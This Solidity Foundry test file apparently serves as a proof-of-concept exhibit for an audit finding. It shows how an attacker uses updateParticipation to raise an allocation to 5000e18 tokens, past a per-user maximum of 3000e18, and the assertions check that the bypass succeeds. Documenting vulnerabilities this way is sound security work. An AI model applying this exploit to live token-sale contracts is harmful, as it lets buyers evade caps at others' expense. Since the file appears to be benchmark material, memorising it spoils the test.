// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_259_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupLaunchGroup();
        _setNonOneToOnePrice();
        _fundAttacker(attacker, 600e18);

        bytes32 partId1 = keccak256("attackerPart1");
        bytes32 partId2 = keccak256("attackerPart2");
        bytes32 userId = keccak256("attackerUser");

        _participate(attacker, partId1, userId, 1000e18);

        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: partId1,
            newLaunchParticipationId: partId2,
            userId: userId,
            userAddress: attacker,
            tokenAmount: 5000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        bytes memory data = abi.encodeWithSelector(Launch.updateParticipation.selector, req, sig);

        vm.prank(attacker);
        bool ok = _bypass("updateParticipation exceeds maxTokenAmountPerUser", address(launch), data);
        assertTrue(ok, "bypass failed");

        ParticipationInfo memory info = launch.getParticipationInfo(partId2);
        assertEq(info.tokenAmount, 5000e18, "token amount not set");
        assertGt(info.tokenAmount, 3000e18, "max per-user limit not exceeded");
    }

    function _setNonOneToOnePrice() private {
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 1e17, isEnabled: true})
        );
    }

    function _fundAttacker(address attacker, uint256 amount) private {
        vm.prank(admin.addr);
        currency.transfer(attacker, amount);
    }

    function _participate(address attacker, bytes32 partId, bytes32 userId, uint256 tokenAmount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: userId,
            userAddress: attacker,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }
}
